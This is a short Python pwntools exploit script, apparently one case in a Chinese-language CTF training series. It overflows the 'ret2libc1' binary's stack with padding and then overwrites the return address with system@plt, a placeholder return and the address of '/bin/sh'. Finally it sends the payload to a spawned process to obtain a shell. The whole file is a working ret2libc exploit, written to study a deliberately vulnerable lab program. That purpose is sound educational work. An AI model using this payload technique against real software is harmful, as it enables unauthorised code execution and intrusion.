#!/usr/bin/env python3
"""案例 4 ret2libc1：程序有 system@plt 和 "/bin/sh"，只缺一个调用。
覆盖返回地址为 system@plt，并在栈上按 cdecl 摆好占位返回地址和参数。"""
import common
from pwn import log, p32


def run():
    elf = common.load("ret2libc1")
    system_plt = elf.plt["system"]
    binsh = next(elf.search(b"/bin/sh"))
    log.info("system@plt = %#x，/bin/sh = %#x", system_plt, binsh)

    payload = b"A" * common.RET_OFFSET
    payload += p32(system_plt)      # main 返回后进入 system
    payload += p32(0xDEADBEEF)      # system 的“返回地址”，只为占位
    payload += p32(binsh)           # system 的第一个参数
    log.info("payload %d 字节：填充 | system@plt | 占位 | /bin/sh", len(payload))

    io = common.spawn("ret2libc1")
    io.sendlineafter(b"RET2LIBC >_<", payload)
    common.pwned(io, "ret2libc1")


if __name__ == "__main__":
    common.run(run)
